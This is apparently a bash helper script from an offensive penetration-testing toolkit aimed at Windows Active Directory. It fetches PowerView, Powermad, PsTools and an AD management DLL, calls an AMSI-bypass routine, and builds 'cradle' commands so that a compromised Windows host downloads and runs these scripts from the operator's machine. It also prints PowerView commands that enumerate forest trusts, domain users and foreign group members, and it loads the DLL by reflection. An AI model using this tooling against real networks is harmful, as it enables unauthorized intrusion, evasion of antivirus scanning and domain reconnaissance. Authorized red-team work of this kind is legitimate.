#!/bin/bash
SCRIPTDIR=$(dirname "${BASH_SOURCE[0]}")
source "$SCRIPTDIR/general.sh"
source "$SCRIPTDIR/.env"
source "$SCRIPTDIR/bloodhound.sh"
source "$SCRIPTDIR/reflection_tools.sh"

download_powerview() {
    if [[ -f "powerview.ps1" ]]; then
        echo "Powerview script already exists, skipping download."
        return 0
    fi
    cp /usr/share/windows-resources/powersploit/Recon/PowerView.ps1 PowerView.ps1    
    local windows_download_type="cradle"
    get_amsi_bypass
    generate_windows_download PowerView.ps1
}

download_powermad() {
    if [[ -d "Powermad" ]]; then
        echo "Powermad script already exists, skipping download."
    else
        local url="https://github.com/Kevin-Robertson/Powermad/archive/refs/heads/master.zip"
        wget "$url" -O powermad.zip >> "$trail_log"
        unzip -o powermad.zip >> "$trail_log"
        mv Powermad-master Powermad
    fi
    generate_windows_download Powermad/Powermad.ps1 Powermad.ps1
    echo '. .\Powermad.ps1;'

}
get_powerview_computers_command() {
    echo '. .\PowerView.ps1;'
    echo 'Get-DomainComputer | select -ExpandProperty name > computers.txt;'
    upload_file 'computers.txt'
}

download_ldap_search() {
    if [[ ! -f "ldap_search.ps1" ]]; then
        cp "$SCRIPTDIR/../ps1/ldap_search.ps1" ldap_search.ps1   
    fi
    generate_windows_download ldap_search.ps1
    echo '. .\ldap_search.ps1;'
}

download_pstools() {
    if [[ ! -f "/tmp/PsTools.zip" ]]; then
        wget "https://download.sysinternals.com/files/PSTools.zip" -O /tmp/PSTools.zip >> "$trail_log"
    fi
    pushd /tmp > /dev/null || exit
    unzip -u PSTools.zip  >> "$trail_log"    
    popd > /dev/null || exit    

}
download_psloggedon() {
    download_pstools
    if [[ ! -f "PsLoggedon.exe" ]]; then
        cp /tmp/PsLoggedon.exe .        
    fi
    generate_windows_download PsLoggedon.exe
    echo '.\PsLoggedon.exe;'
}

forest_enumerate_windows() {
    download_powerview
    echo '([System.DirectoryServices.ActiveDirectory.Forest]::GetCurrentForest()).GetAllTrustRelationships()'
    local domain_argument=""
    if [[ -z $parent_domain_fqdn ]]; then
        echo "Parent domain FQDN is not specified."
    else
        domain_argument="-Domain $parent_domain_fqdn"
    fi
    echo "Get-DomainTrust $domain_argument"
    echo 'Get-DomainTrustMapping'
    local domain_argument=""
    if [[ -z $target_domain_fqdn ]]; then
        echo "Target domain FQDN is not specified."        
    else
        domain_argument="-Domain $target_domain_fqdn"
    fi
    echo "Get-DomainUser $domain_argument"
    echo "Get-DomainForeignGroupMember $domain_argument"
    if [[ -z $target_username_sid ]]; then
        echo "Target username SID is not specified."
    else
        echo "ConvertFrom-SID $target_username_sid -domain $target_domain_fqdn"
    fi
}

download_activedirectory_powershell() {
    local url_dll="https://github.com/samratashok/ADModule/raw/refs/heads/master/Microsoft.ActiveDirectory.Management.dll"
    local target_dll="Microsoft.ActiveDirectory.Management.dll"
    if [[ ! -f "$target_dll" ]]; then
        wget "$url_dll" -O "$target_dll" >> "$trail_log"
    fi
    create_import_module_reflection "$target_dll"
}